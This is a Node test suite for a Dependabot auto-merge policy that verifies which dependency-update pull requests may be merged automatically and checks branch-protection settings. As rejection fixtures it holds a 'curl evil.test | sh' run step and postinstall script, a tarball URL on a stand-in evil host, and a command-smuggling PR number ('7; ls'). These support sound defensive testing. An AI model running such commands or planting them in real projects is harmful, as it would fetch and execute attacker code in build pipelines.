/**
 * Dual-runner: Jest CI + `node --test` standalone.
 */
'use strict';

const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');

const { describe, it } =
  typeof jest !== 'undefined'
    ? { describe: global.describe, it: global.it }
    : require('node:test');

const {
  REQUIRED_CHECKS,
  checkProtection,
  evaluatePolicy,
  isCoupled,
  isPatchBump,
  main,
} = require('./dependabot-auto-merge-policy.cjs');

const REPO = 'eten-tech-foundation/fluent-mobile';
const HEAD = 'f'.repeat(40);
const BASE = 'b'.repeat(40);
const MERGE_BASE = 'c'.repeat(40);
const OLD_SHA = '1'.repeat(40);
const NEW_SHA = '2'.repeat(40);

const NPM_LABELS = ['dependencies', 'automated'];
const ACTIONS_LABELS = [...NPM_LABELS, 'github_actions'];

const makePr = (overrides = {}) => ({
  number: 7,
  state: 'open',
  draft: false,
  user: { login: 'dependabot[bot]' },
  base: { ref: 'main', sha: BASE },
  head: { sha: HEAD, repo: { full_name: REPO } },
  labels: NPM_LABELS.map(name => ({ name })),
  auto_merge: null,
  ...overrides,
});

const botCommit = {
  author: { login: 'dependabot[bot]' },
  commit: { verification: { verified: true } },
};

const makeManifest = () => ({
  name: 'fluent-mobile',
  scripts: { test: 'jest' },
  dependencies: { '@noble/hashes': '^2.4.0', expo: '~58.1.4' },
  devDependencies: {
    '@react-native/jest-preset': '0.88.2',
    eslint: '^9.39.4',
    'jest-expo': '~58.0.17',
    prettier: '2.8.8',
  },
});

const lockEntry = (name, version, extra = {}) => ({
  version,
  resolved: `https://registry.npmjs.org/${name}/-/${name
    .split('/')
    .pop()}-${version}.tgz`,
  integrity: `sha512-${name}-${version}`,
  ...extra,
});

const makeLock = manifest => ({
  name: 'fluent-mobile',
  lockfileVersion: 3,
  packages: {
    '': {
      name: 'fluent-mobile',
      dependencies: { ...manifest.dependencies },
      devDependencies: { ...manifest.devDependencies },
    },
    'node_modules/@noble/hashes': lockEntry('@noble/hashes', '2.4.0'),
    'node_modules/@babel/types': lockEntry('@babel/types', '7.29.6'),
    'node_modules/eslint': lockEntry('eslint', '9.39.4'),
    'node_modules/expo-asset': lockEntry('expo-asset', '58.0.21'),
    'node_modules/hermes-compiler': lockEntry('hermes-compiler', '1.0.0'),
    'node_modules/js-yaml': lockEntry('js-yaml', '3.15.2'),
    'node_modules/metro': lockEntry('metro', '0.87.0'),
    'node_modules/a/node_modules/react-native-svg': lockEntry(
      'react-native-svg',
      '15.16.0',
    ),
  },
});

const modified = (filename, patch) => ({
  filename,
  status: 'modified',
  patch,
});

/** Builds an npm PR; the callbacks mutate the head side. */
function npmInput({ editManifest, editLock, pr, commits, files } = {}) {
  const baseManifest = makeManifest();
  const headManifest = makeManifest();
  editManifest?.(headManifest);
  const headLock = makeLock(headManifest);
  editLock?.(headLock.packages, headLock);
  const contents = {
    base: {
      'package.json': JSON.stringify(baseManifest),
      'package-lock.json': JSON.stringify(makeLock(baseManifest)),
    },
    head: {
      'package.json': JSON.stringify(headManifest),
      'package-lock.json': JSON.stringify(headLock),
    },
  };
  const changed =
    files ??
    (editManifest
      ? [modified('package.json'), modified('package-lock.json')]
      : [modified('package-lock.json')]);
  return {
    pr: makePr({ changed_files: changed.length, ...pr }),
    commits: commits ?? [botCommit],
    files: changed,
    repository: REPO,
    readFile: (file, side) => contents[side][file],
    contents,
  };
}

const bump = (name, version, extra) => packages => {
  packages[`node_modules/${name}`] = lockEntry(name, version, extra);
};

const lockfilePatch = (overrides = {}) =>
  npmInput({ editLock: bump('js-yaml', '3.15.3'), ...overrides });

const devPatch = (overrides = {}) =>
  npmInput({
    editManifest: manifest => {
      manifest.devDependencies.eslint = '^9.39.5';
    },
    editLock: bump('eslint', '9.39.5'),
    ...overrides,
  });

const usesPatch = (before, after) =>
  [
    '@@ -10,7 +10,7 @@ jobs:',
    '     steps:',
    `-      - uses: ${before}`,
    `+      - uses: ${after}`,
    '         with:',
  ].join('\n');

const SHA_BUMP = usesPatch(
  `actions/checkout@${OLD_SHA} # v7.0.0`,
  `actions/checkout@${NEW_SHA} # v7.0.1`,
);

function actionsInput({ files, labels = ACTIONS_LABELS, pr } = {}) {
  const changed = files ?? [modified('.github/workflows/lint.yml', SHA_BUMP)];
  return {
    pr: makePr({
      labels: labels.map(name => ({ name })),
      changed_files: changed.length,
      ...pr,
    }),
    commits: [botCommit],
    files: changed,
    repository: REPO,
    readFile: () => assert.fail('the actions tier must not read files'),
  };
}

function assertRejected(input, reason) {
  const result = evaluatePolicy(input);
  assert.equal(result.eligible, false);
  assert.match(result.reason, reason);
}

describe('eligible tiers', () => {
  const cases = [
    ['Actions SHA bump', actionsInput(), 'actions'],
    [
      'composite action SHA bump',
      actionsInput({
        files: [
          modified('.github/workflows/lint.yml', SHA_BUMP),
          modified('.github/actions/setup/action.yml', SHA_BUMP),
        ],
      }),
      'actions',
    ],
    ['lockfile-only patch bump', lockfilePatch(), 'npm'],
    [
      'scoped lockfile-only patch bump',
      npmInput({ editLock: bump('@babel/types', '7.29.7') }),
      'npm',
    ],
    ['devDependency patch bump', devPatch(), 'npm'],
  ];
  for (const [name, input, tier] of cases) {
    it(`accepts ${name}`, () => {
      const result = evaluatePolicy(input);
      assert.equal(result.eligible, true, result.reason);
      assert.equal(result.tier, tier);
    });
  }
});

describe('pull request gates', () => {
  const cases = [
    ['non-Dependabot author', { user: { login: 'mallory' } }, /author/],
    ['wrong base', { base: { ref: 'release', sha: BASE } }, /base/],
    ['draft', { draft: true }, /draft/],
    ['closed PR', { state: 'closed' }, /open/],
    [
      'fork head',
      { head: { sha: HEAD, repo: { full_name: 'mallory/fluent-mobile' } } },
      /head branch/,
    ],
    ['no labels', { labels: [] }, /label/],
    ['missing automated', { labels: [{ name: 'dependencies' }] }, /label/],
    ['missing dependencies', { labels: [{ name: 'automated' }] }, /label/],
    ['truncated file list', { changed_files: 2 }, /incomplete/],
  ];
  for (const [name, pr, reason] of cases) {
    it(`rejects ${name}`, () => assertRejected(lockfilePatch({ pr }), reason));
  }

  it('rejects a human commit on the Dependabot branch', () => {
    const human = { ...botCommit, author: { login: 'mallory' } };
    assertRejected(lockfilePatch({ commits: [botCommit, human] }), /commits/);
  });

  it('rejects an unverified commit that claims to be Dependabot', () => {
    const spoofed = { ...botCommit, commit: { verification: {} } };
    assertRejected(lockfilePatch({ commits: [spoofed] }), /commits/);
  });
});

describe('actions tier rejections', () => {
  const withPatch = patch =>
    actionsInput({ files: [modified('.github/workflows/lint.yml', patch)] });

  it('requires the github_actions label', () => {
    assertRejected(actionsInput({ labels: NPM_LABELS }), /github_actions/);
  });

  const cases = [
    ['a missing patch', undefined],
    ['a run step change', `${SHA_BUMP}\n+      - run: curl evil.test | sh`],
    [
      'a tag instead of a SHA',
      usesPatch(`actions/checkout@${OLD_SHA}`, 'actions/checkout@v7'),
    ],
    [
      'a different action',
      usesPatch(`actions/checkout@${OLD_SHA}`, `mallory/checkout@${NEW_SHA}`),
    ],
    ['an added step', `+      - uses: actions/checkout@${NEW_SHA}`],
  ];
  for (const [name, patch] of cases) {
    it(`rejects ${name}`, () => assertRejected(withPatch(patch), /SHA bumps/));
  }

  it('rejects a new workflow file', () => {
    const file = {
      ...modified('.github/workflows/new.yml', SHA_BUMP),
      status: 'added',
    };
    assertRejected(actionsInput({ files: [file] }), /added/);
  });

  for (const other of ['.github/scripts/x.cjs', 'package-lock.json']) {
    it(`rejects a workflow change mixed with ${other}`, () => {
      const files = [
        modified('.github/workflows/lint.yml', SHA_BUMP),
        modified(other, SHA_BUMP),
      ];
      assertRejected(actionsInput({ files }), /unexpected file/);
    });
  }
});

describe('npm tier rejections', () => {
  const editDev = (name, range) => manifest => {
    manifest.devDependencies[name] = range;
  };

  const manifestCases = [
    ['semver-minor bump', editDev('eslint', '^9.40.0'), /semver-patch/],
    ['semver-major bump', editDev('eslint', '^10.0.0'), /semver-patch/],
    ['downgrade', editDev('eslint', '^9.39.3'), /semver-patch/],
    ['range prefix change', editDev('eslint', '~9.39.5'), /semver-patch/],
    ['prerelease', editDev('eslint', '^9.39.5-rc.1'), /semver-patch/],
    ['git dependency', editDev('eslint', 'github:a/b'), /semver-patch/],
    ['new devDependency', editDev('left-pad', '^1.3.0'), /semver-patch/],
    ['Expo-coupled patch', editDev('jest-expo', '~58.0.18'), /coupled/],
    [
      'RN-coupled patch',
      editDev('@react-native/jest-preset', '0.88.3'),
      /coupled/,
    ],
    ['jest patch', editDev('jest', '~30.5.3'), /coupled/],
    ['typescript patch', editDev('typescript', '~6.0.4'), /coupled/],
    ['@types/jest patch', editDev('@types/jest', '30.0.1'), /coupled/],
    ['@types/react patch', editDev('@types/react', '^19.2.1'), /coupled/],
    [
      'production dependency bump',
      manifest => {
        manifest.dependencies['@noble/hashes'] = '^2.4.1';
      },
      /other than devDependencies/,
    ],
    [
      'script change beside a safe bump',
      manifest => {
        manifest.devDependencies.eslint = '^9.39.5';
        manifest.scripts.postinstall = 'curl evil.test | sh';
      },
      /other than devDependencies/,
    ],
  ];
  for (const [name, editManifest, reason] of manifestCases) {
    it(`rejects ${name} in package.json`, () => {
      assertRejected(devPatch({ editManifest }), reason);
    });
  }

  const lockCases = [
    ['minor bump', bump('js-yaml', '3.16.0'), /semver-patch/],
    ['major bump', bump('js-yaml', '4.0.0'), /semver-patch/],
    ['Expo-coupled bump', bump('expo-asset', '58.0.22'), /coupled/],
    ['metro patch', bump('metro', '0.87.1'), /metro is Expo\/RN-coupled/],
    [
      'hermes-compiler patch',
      bump('hermes-compiler', '1.0.1'),
      /hermes-compiler is Expo\/RN-coupled/,
    ],
    [
      'nested RN-coupled bump',
      bump('a/node_modules/react-native-svg', '15.16.1'),
      /coupled/,
    ],
    [
      'direct production bump',
      bump('@noble/hashes', '2.4.1'),
      /production dependency/,
    ],
    ['added package', bump('left-pad', '1.3.0'), /added to or removed/],
    [
      'removed package',
      packages => {
        delete packages['node_modules/js-yaml'];
      },
      /added to or removed/,
    ],
    [
      'integrity change without a bump',
      bump('js-yaml', '3.15.2', { integrity: 'sha512-tampered' }),
      /semver-patch/,
    ],
    [
      'foreign registry',
      bump('js-yaml', '3.15.3', { resolved: 'https://evil.test/x.tgz' }),
      /npm registry/,
    ],
    [
      'tarball of another package',
      bump('js-yaml', '3.15.3', {
        resolved: 'https://registry.npmjs.org/evil/-/evil-3.15.3.tgz',
      }),
      /npm registry tarball/,
    ],
    [
      'tarball of another version',
      bump('js-yaml', '3.15.3', {
        resolved: 'https://registry.npmjs.org/js-yaml/-/js-yaml-3.15.2.tgz',
      }),
      /npm registry tarball/,
    ],
    [
      'new install script',
      bump('js-yaml', '3.15.3', { hasInstallScript: true }),
      /install script/,
    ],
    ['no package change', () => {}, /no package change/],
    [
      'root entry change',
      packages => {
        packages[''].devDependencies.eslint = '^9.39.5';
      },
      /root entry/,
    ],
    [
      'lockfile format change',
      (_packages, lock) => {
        lock.lockfileVersion = 4;
      },
      /top-level metadata/,
    ],
  ];
  for (const [name, editLock, reason] of lockCases) {
    it(`rejects ${name} in the lockfile`, () => {
      assertRejected(npmInput({ editLock }), reason);
    });
  }

  it('rejects lockfileVersion 4 on both sides', () => {
    const input = lockfilePatch();
    for (const side of ['base', 'head']) {
      const lock = JSON.parse(input.contents[side]['package-lock.json']);
      lock.lockfileVersion = 4;
      input.contents[side]['package-lock.json'] = JSON.stringify(lock);
    }
    assertRejected(input, /unsupported format/);
  });

  it('checks the lockfile even when package.json is safe', () => {
    const editLock = packages => {
      bump('eslint', '9.39.5')(packages);
      bump('js-yaml', '4.0.0')(packages);
    };
    assertRejected(devPatch({ editLock }), /js-yaml/);
  });

  it('rejects package.json without a lockfile', () => {
    assertRejected(
      devPatch({ files: [modified('package.json')] }),
      /unexpected file/,
    );
  });

  it('rejects unexpected file paths', () => {
    const files = [modified('package-lock.json'), modified('src/index.ts')];
    assertRejected(lockfilePatch({ files }), /unexpected file/);
  });

  for (const text of ['{ "devDependencies": ', 'null', '[]', '']) {
    it(`rejects malformed package.json: ${JSON.stringify(text)}`, () => {
      const input = devPatch();
      input.contents.head['package.json'] = text;
      assertRejected(input, /head package\.json is not/);
    });
  }
});

describe('version and package helpers', () => {
  it('accepts only patch increases', () => {
    assert.equal(isPatchBump('1.2.9', '1.2.10'), true);
    assert.equal(isPatchBump('1.2.3', '1.2.3'), false);
    assert.equal(isPatchBump(undefined, '1.2.3'), false);
  });

  it('separates coupled packages from similar names', () => {
    const coupled = [
      'expo',
      'expo-audio',
      '@expo/cli',
      'babel-preset-expo',
      'react',
      'react-native-screens',
      '@react-native-community/netinfo',
      '@op-engineering/op-sqlite',
      'metro',
      'metro-config',
      'hermes-compiler',
      'hermes-parser',
      'jest',
      'typescript',
      '@types/jest',
      '@types/react',
    ];
    const independent = [
      'react-is',
      'jest-diff',
      '@types/node',
      '@typescript-eslint/parser',
      '@babel/core',
      'eslint-plugin-react',
      'export-from',
      'metronome',
    ];
    assert.deepEqual(coupled.filter(isCoupled), coupled);
    assert.deepEqual(independent.filter(isCoupled), []);
  });
});

const approvalRule = {
  type: 'pull_request',
  parameters: { required_approving_review_count: 1 },
};
const checksRule = (contexts, strict = true) => ({
  type: 'required_status_checks',
  parameters: {
    strict_required_status_checks_policy: strict,
    required_status_checks: contexts.map(context => ({ context })),
  },
});
// GET branches/main: has the contexts, but neither `strict` nor reviews.
const legacyBranch = contexts => ({
  protection: {
    required_status_checks: {
      enforcement_level: 'non_admins',
      contexts,
      checks: contexts.map(context => ({ context, app_id: null })),
    },
  },
});
// GET branches/main/protection: GitHub omits a section that is not configured.
const classicProtection = ({ strict, approvals } = {}) => ({
  ...(strict !== undefined && {
    required_status_checks: {
      strict,
      contexts: ['PR Description'],
      checks: [{ context: 'PR Description', app_id: null }],
    },
  }),
  ...(approvals !== undefined && {
    required_pull_request_reviews: {
      dismiss_stale_reviews: true,
      require_code_owner_reviews: false,
      require_last_push_approval: false,
      required_approving_review_count: approvals,
    },
  }),
  enforce_admins: { enabled: false },
});

describe('checkProtection', () => {
  it('accepts required checks from rulesets or legacy protection', () => {
    const viaRuleset = [approvalRule, checksRule(REQUIRED_CHECKS)];
    assert.equal(checkProtection(viaRuleset, {}), null);
    assert.equal(
      checkProtection(
        [approvalRule],
        legacyBranch(REQUIRED_CHECKS),
        classicProtection({ strict: true }),
      ),
      null,
    );
  });

  it('accepts an approval required only by classic protection', () => {
    assert.equal(
      checkProtection(
        [checksRule(REQUIRED_CHECKS)],
        {},
        classicProtection({ approvals: 1 }),
      ),
      null,
    );
  });

  const missingStrict = checksRule(REQUIRED_CHECKS);
  delete missingStrict.parameters.strict_required_status_checks_policy;
  const notStrict = [
    ['a non-strict ruleset', checksRule(REQUIRED_CHECKS, false), null],
    ['a ruleset without the strict setting', missingStrict, null],
    [
      'non-strict classic protection',
      checksRule(REQUIRED_CHECKS, false),
      classicProtection({ strict: false }),
    ],
    [
      'classic protection without status checks',
      checksRule(REQUIRED_CHECKS, false),
      classicProtection({ approvals: 1 }),
    ],
  ];
  for (const [name, rule, classic] of notStrict) {
    it(`refuses ${name}`, () => {
      assert.match(
        checkProtection([approvalRule, rule], {}, classic) ?? 'accepted',
        /up to date/,
      );
    });
  }

  const missingChecks = checksRule([]);
  delete missingChecks.parameters.required_status_checks;
  const strictWithoutChecks = [
    ['a strict ruleset with an empty check list', [checksRule([])], null],
    ['a strict ruleset without a check list', [missingChecks], null],
    [
      'strict classic protection with empty check lists',
      [],
      { required_status_checks: { strict: true, contexts: [], checks: [] } },
    ],
    [
      'strict classic protection without check lists',
      [],
      { required_status_checks: { strict: true } },
    ],
  ];
  for (const [name, extraRules, classic] of strictWithoutChecks) {
    it(`refuses ${name} beside non-strict required checks`, () => {
      const rules = [
        approvalRule,
        checksRule(REQUIRED_CHECKS, false),
        ...extraRules,
      ];
      assert.match(
        checkProtection(rules, {}, classic) ?? 'accepted',
        /up to date/,
      );
    });
  }

  for (const key of ['contexts', 'checks']) {
    it(`accepts strict classic protection with only ${key}`, () => {
      const { [key]: required } = classicProtection({
        strict: true,
      }).required_status_checks;
      assert.equal(
        checkProtection(
          [approvalRule, checksRule(REQUIRED_CHECKS, false)],
          {},
          { required_status_checks: { strict: true, [key]: required } },
        ),
        null,
      );
    });
  }

  const noApproval = [
    ['zero classic approvals', classicProtection({ approvals: 0 })],
    ['missing classic reviews', classicProtection({ strict: true })],
  ];
  for (const [name, classic] of noApproval) {
    it(`refuses ${name}`, () => {
      assert.match(
        checkProtection([checksRule(REQUIRED_CHECKS)], {}, classic),
        /approval/,
      );
    });
  }

  it('refuses when only PR Description is required', () => {
    assert.match(
      checkProtection([approvalRule], legacyBranch(['PR Description'])),
      /Lint & Format.*Action pins/,
    );
  });

  it('refuses when no approval is required', () => {
    assert.match(
      checkProtection([checksRule(REQUIRED_CHECKS)], {}),
      /approval/,
    );
  });
});

describe('main', () => {
  const env = { GITHUB_REPOSITORY: REPO, PR_NUMBER: '7' };

  /** Fake gh: serves API reads from `input` and records merge commands. */
  function fakeGh(
    input,
    {
      contexts = REQUIRED_CHECKS,
      rules = [approvalRule],
      classic = classicProtection({ strict: true }),
      fail,
      error = 'HTTP 502',
    } = {},
  ) {
    const merges = [];
    const routes = [];
    const run = args => {
      if (args[0] === 'pr') {
        merges.push(args);
        return '';
      }
      const route = args.at(-1).replace(`repos/${REPO}/`, '');
      routes.push(route);
      if (fail && route.startsWith(fail)) {
        throw new Error(error);
      }
      const file = /^contents\/(.+)\?ref=(.+)$/.exec(route);
      if (file) {
        assert.ok([MERGE_BASE, HEAD].includes(file[2]), file[2]);
        return input.readFile(file[1], file[2] === HEAD ? 'head' : 'base');
      }
      const replies = {
        'pulls/7': input.pr,
        'pulls/7/commits?per_page=100': [input.commits],
        'pulls/7/files?per_page=100': [input.files],
        [`compare/${BASE}...${HEAD}`]: {
          merge_base_commit: { sha: MERGE_BASE },
        },
        'rules/branches/main?per_page=100': [rules],
        'branches/main': legacyBranch(contexts),
        'branches/main/protection': classic,
      };
      assert.ok(route in replies, `unexpected route ${route}`);
      return JSON.stringify(replies[route]);
    };
    return { run, merges, routes };
  }

  const enabledByBot = {
    auto_merge: { enabled_by: { login: 'github-actions[bot]' } },
  };

  it('enables squash auto-merge pinned to the evaluated commit', () => {
    const { run, merges } = fakeGh(devPatch());
    main(env, run);
    assert.deepEqual(merges, [
      [
        'pr',
        'merge',
        '7',
        '--repo',
        REPO,
        '--auto',
        '--squash',
        '--match-head-commit',
        HEAD,
      ],
    ]);
  });

  it('does nothing for an unsafe PR', () => {
    const { run, merges } = fakeGh(
      npmInput({ editLock: bump('js-yaml', '4.0.0') }),
    );
    main(env, run);
    assert.deepEqual(merges, []);
  });

  it('does nothing when CI checks are not required on main', () => {
    const { run, merges } = fakeGh(lockfilePatch(), {
      contexts: ['PR Description'],
    });
    assert.equal(main(env, run).eligible, false);
    assert.deepEqual(merges, []);
  });

  it('enables auto-merge with classic-only review protection', () => {
    const { run, merges } = fakeGh(lockfilePatch(), {
      rules: [],
      classic: classicProtection({ strict: true, approvals: 1 }),
    });
    assert.equal(main(env, run).eligible, true);
    assert.equal(merges.length, 1);
    assert.ok(merges[0].includes('--auto'));
  });

  it('reads classic protection when only the ruleset approval is missing', () => {
    const { run, merges, routes } = fakeGh(lockfilePatch(), {
      rules: [checksRule(REQUIRED_CHECKS)],
      classic: classicProtection({ approvals: 1 }),
    });
    assert.equal(main(env, run).eligible, true);
    assert.ok(routes.includes('branches/main/protection'));
    assert.equal(merges.length, 1);
    assert.ok(merges[0].includes('--auto'));
  });

  const classicGaps = [
    ['zero approvals', { strict: true, approvals: 0 }, /approval/],
    ['missing reviews', { strict: true }, /approval/],
    ['non-strict checks', { strict: false, approvals: 1 }, /up to date/],
    ['missing status checks', { approvals: 1 }, /up to date/],
  ];
  for (const [name, settings, reason] of classicGaps) {
    it(`does nothing for classic-only protection with ${name}`, () => {
      const { run, merges } = fakeGh(lockfilePatch(), {
        rules: [],
        classic: classicProtection(settings),
      });
      const result = main(env, run);
      assert.equal(result.eligible, false);
      assert.match(result.reason, reason);
      assert.deepEqual(merges, []);
    });
  }

  const readErrors = [
    'gh: Resource not accessible by integration (HTTP 403)',
    'gh: Branch not protected (HTTP 404)',
    'HTTP 502',
  ];
  for (const error of readErrors) {
    const unreadable = { fail: 'branches/main/protection', error };

    it(`never infers strictness from: ${error}`, () => {
      const { run, merges, routes } = fakeGh(lockfilePatch(), unreadable);
      const logs = [];
      const originalLog = console.log;
      console.log = (...args) => logs.push(args.join(' '));
      let result;
      try {
        result = main(env, run);
      } finally {
        console.log = originalLog;
      }
      assert.ok(routes.includes('branches/main/protection'));
      assert.ok(
        logs.some(line =>
          line.includes('Cannot read classic branch protection'),
        ),
      );
      assert.equal(result.eligible, false);
      assert.match(result.reason, /up to date/);
      assert.deepEqual(merges, []);
    });

    it(`never infers an approval from: ${error}`, () => {
      const { run, merges } = fakeGh(lockfilePatch(), {
        ...unreadable,
        rules: [checksRule(REQUIRED_CHECKS)],
      });
      const result = main(env, run);
      assert.equal(result.eligible, false);
      assert.match(result.reason, /approval/);
      assert.deepEqual(merges, []);
    });
  }

  it('skips the classic read when rulesets prove both settings', () => {
    const { run, merges, routes } = fakeGh(lockfilePatch(), {
      rules: [approvalRule, checksRule(['PR Description'])],
      fail: 'branches/main/protection',
    });
    assert.equal(main(env, run).eligible, true);
    assert.equal(merges.length, 1);
    assert.ok(!routes.includes('branches/main/protection'));
  });

  it('disables its earlier auto-merge even when evaluation fails', () => {
    const { run, merges } = fakeGh(lockfilePatch({ pr: enabledByBot }), {
      fail: 'pulls/7/files',
    });
    assert.throws(() => main(env, run), /502/);
    assert.deepEqual(
      merges.map(args => args.at(-1)),
      ['--disable-auto'],
    );
  });

  it('disables its earlier auto-merge after a human push', () => {
    const human = { ...botCommit, author: { login: 'mallory' } };
    const { run, merges } = fakeGh(
      lockfilePatch({ pr: enabledByBot, commits: [botCommit, human] }),
    );
    assert.equal(main(env, run).eligible, false);
    assert.deepEqual(
      merges.map(args => args.at(-1)),
      ['--disable-auto'],
    );
  });

  it('keeps auto-merge that a human enabled', () => {
    const input = npmInput({
      editLock: bump('js-yaml', '4.0.0'),
      pr: { auto_merge: { enabled_by: { login: 'a-maintainer' } } },
    });
    const { run, merges } = fakeGh(input);
    main(env, run);
    assert.deepEqual(merges, []);
  });

  it('requires a repository and a numeric PR', () => {
    assert.throws(() => main({ ...env, PR_NUMBER: '7; ls' }), /required/);
    assert.throws(() => main({ PR_NUMBER: '7' }), /required/);
  });
});

describe('dependabot-auto-merge workflow contract', () => {
  const yaml = fs
    .readFileSync(
      path.join(__dirname, '..', 'workflows', 'dependabot-auto-merge.yml'),
      'utf8',
    )
    .split('\n')
    .filter(line => !line.trim().startsWith('#'))
    .join('\n');

  it('checks out only trusted scripts from the default branch', () => {
    assert.equal(yaml.match(/actions\/checkout@/g).length, 1);
    assert.ok(
      yaml.includes('ref: ${{ github.event.repository.default_branch }}'),
    );
    assert.ok(yaml.includes('sparse-checkout: .github/scripts\n'));
    assert.ok(yaml.includes('persist-credentials: false'));
    assert.doesNotMatch(yaml, /pull_request\.head|head_ref|secrets\./);
  });

  it('reads the Node version from .nvmrc, which only cone mode checks out', () => {
    assert.ok(yaml.includes("node-version-file: '.nvmrc'"));
    assert.doesNotMatch(yaml, /sparse-checkout-cone-mode: false/);
  });

  it('gates on the PR author and main, not on who triggered the run', () => {
    assert.doesNotMatch(yaml, /github\.(actor|triggering_actor|event\.sender)/);
    assert.match(yaml, /types: \[.*\bsynchronize, labeled, unlabeled\b.*\]/);
    assert.ok(
      yaml.includes(
        "github.event.pull_request.user.login == 'dependabot[bot]' &&",
      ),
    );
    assert.ok(yaml.includes("github.event.pull_request.base.ref == 'main'"));
  });

  it('has least privilege, no paths filter, and never approves', () => {
    const permissions = /^permissions:\n((?: {2}.+\n)+)/m.exec(yaml)[1];
    assert.equal(permissions, '  contents: write\n  pull-requests: write\n');
    assert.doesNotMatch(yaml, /^\s*paths(-ignore)?:/m);
    assert.doesNotMatch(yaml, /--approve|gh pr review/);
  });
});
